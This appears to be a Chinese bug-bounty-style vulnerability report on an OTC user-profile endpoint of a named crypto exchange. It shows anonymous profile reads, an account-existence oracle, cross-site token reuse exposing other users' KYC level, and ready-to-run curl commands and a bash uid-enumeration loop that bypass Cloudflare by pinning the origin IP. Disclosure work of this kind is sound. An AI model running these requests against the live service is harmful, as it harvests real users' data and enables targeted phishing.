# zke OTC 用户资料接口匿名读取 + 用户枚举（person_home_page）

## 一、漏洞定位

- 入口：`https://mco.zke.com/fe-otc-api/otc/person_home_page`（POST，JSON）
- 后端链路：Cloudflare → AWS ALB `13.113.110.183:443` → Envoy → OTC 业务网关
- 前端：SPA，业务模板在 `chunk-b49e0c1e`

接口语义是"查某个 uid 的 OTC 主页"，但：

1. 不要求登录/Token（匿名可调用）；
2. 不校验 `uid` 与调用者身份的关系（任意 uid 都能查）；
3. 返回字段多于前端实际使用字段。

前端模板只渲染 `otcNickName` / `completeOrders` / `complainNum` / `authLevel`，
`lastLoginTime` / `registerTime` 从未在前端展示——属于后端多给的敏感字段。

## 二、前置条件

- 能连通 443；本机有系统代理/TUN 时 **必须** `--noproxy '*'`（否则拿到代理页或 CF 挑战页，造成假阴性/假阳性）。
- 建议 `--resolve mco.zke.com:443:13.113.110.183` 钉死源站，绕开 Cloudflare 的限速与改写。
- 目标 uid 必须是该 OTC 租户下**存在 OTC 记录**的用户；主站（现货/合约）uid 常返回 code 5，需先用已知有效 uid 校准。
- 无需 Cookie，无需 `exchange-token`。

## 三、复现请求

### 1. 匿名读取（正例）

```http
POST /fe-otc-api/otc/person_home_page HTTP/1.1
Host: mco.zke.com
Content-Type: application/json

{"uid":35517358}
```

```bash
curl -sS --noproxy '*' --resolve mco.zke.com:443:13.113.110.183 -i \
  -X POST 'https://mco.zke.com/fe-otc-api/otc/person_home_page' \
  -H 'Content-Type: application/json' -d '{"uid":35517358}'
```

实测应答（PII 已脱敏，字段名保持原样）：

```json
HTTP/1.1 200
{"code":0,"msg":"Success","data":{
  "otcNickName":"gridRobot_<REDACTED>",
  "lastLoginTime":"<REDACTED>",
  "registerTime":"<REDACTED>",
  "authLevel":<REDACTED>,
  "completeOrders":0,
  "complainNum":0,
  "identity":0
}}
```

判据：`code = 0` 且 `data` 内出现 `lastLoginTime` / `registerTime` / `authLevel`。
注意 `otcNickName` 的尾部数字不等于请求里的 uid，不要拿昵称反推 uid。

### 2. 阴性对照 / 存在性 oracle

同一端点、同一 body 形状，仅换 uid：

```http
POST /fe-otc-api/otc/person_home_page HTTP/1.1
Host: mco.zke.com
Content-Type: application/json

{"uid":870712}
```

```json
{"code":5,"msg":"Parameter error"}
```

- `code 0` → 该 uid 存在且有 OTC 记录
- `code 5` → 该 uid 不存在 / 无 OTC 记录 / 参数非法

两者无需任何凭据即可区分，等于一个免费的账号存在性探测接口（配合 uid 递增可批量）。

### 3. 登录视角：额外泄露 identity（KYC 级别）

携带 `www.zke.com` 签发的普通用户会话头（64 位 hex）：

```http
POST /fe-otc-api/otc/person_home_page HTTP/1.1
Host: mco.zke.com
Content-Type: application/json
exchange-token: <普通用户 token，uid=35517352>

{"uid":35517358}
```

应答 `code 0`，`data.identity` 由匿名的 `0` 变为 `2`。

结论：
- 任一登录用户可读取**他人**的实名/KYC 认证等级；
- `www` 入口签发的 token 被 `mco` 入口直接接受（跨入口会话互通），横向利用面更大。

## 四、批量枚举（低速率）

```bash
for u in $(seq 300000 300200); do
  body=$(curl -sS --noproxy '*' --resolve mco.zke.com:443:13.113.110.183 \
    -X POST 'https://mco.zke.com/fe-otc-api/otc/person_home_page' \
    -H 'Content-Type: application/json' -d "{\"uid\":$u}")
  code=$(printf '%s' "$body" | sed -n 's/.*"code":\([0-9-]*\).*/\1/p')
  echo "$u $code"
  sleep 1
done
```

- 串行、≥1s/请求；遇 429/5xx 退避 60s。
- 只记录 `code`，不落盘他人 PII。
- uid 空间连续性未知，命中率靠实际分布，不要假定从 1 起。

## 五、失败原因排查

| 现象 | 原因 |
|---|---|
| 返回 HTML / 403 / 挑战页 | 走了本地代理，或未 `--resolve` 直连源站 |
| 404 / 网关错误 | 用 `www.zke.com` 打 `/fe-otc-api/*`，该前缀只在 OTC 入口（mco/otc/motc）有效 |
| 全部 `code 5` | uid 来自主站而非 OTC 租户，或该用户无 OTC 记录；先用已知有效 uid 校准 |
| 400 / 直接断开 | 缺 `Content-Type: application/json` |

## 六、影响与边界

- 影响：用户 OTC 昵称、登录时间、注册时间、认证等级、订单完成数、投诉数的批量读取；账号存在性枚举；登录后可读他人实名/KYC 等级。
- 不涉及：余额、交易明细、手机号/邮箱明文（本次未观察到）。
- 定级：low（聚合后可用于社工/定向钓鱼/账号画像，单体敏感度低）。